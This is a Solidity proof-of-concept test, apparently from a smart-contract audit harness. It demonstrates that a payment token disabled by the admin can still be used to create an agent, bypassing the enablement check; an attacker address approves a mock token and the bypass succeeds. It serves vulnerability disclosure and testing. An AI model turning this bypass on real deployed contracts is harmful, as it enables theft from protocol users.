// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address token = address(mockToken);

        // Admin adds token, sets a nonzero create cost, then disables it.
        blueprint.addPaymentAddress(token);
        blueprint.setCreateAgentTokenCost(token, 1e18);
        blueprint.removePaymentAddress(token);

        // Token remains publicly enumerable but is disabled.
        address[] memory addrs = blueprint.getPaymentAddresses();
        bool found;
        for (uint256 i = 0; i < addrs.length; i++) {
            if (addrs[i] == token) {
                found = true;
                break;
            }
        }
        assertTrue(found, "token not enumerated");
        assertFalse(blueprint.paymentAddressEnableMp(token), "token still enabled");

        // Attacker has dust balance and approves the protocol.
        address attacker = address(0xBEEF);
        mockToken.mint(attacker, 1e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("disabled-token-probe");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid,
            "proposal",
            address(0),
            "server",
            token
        );

        vm.prank(attacker);
        bool ok = _bypass("createAgentWithDisabledToken", address(blueprint), data);

        // Harmful outcome: the disabled token bypasses the enablement check.
        // If the check is enforced (no vulnerability), this assertion fails.
        assertTrue(ok, "enablement check enforced - no bypass");
    }
}

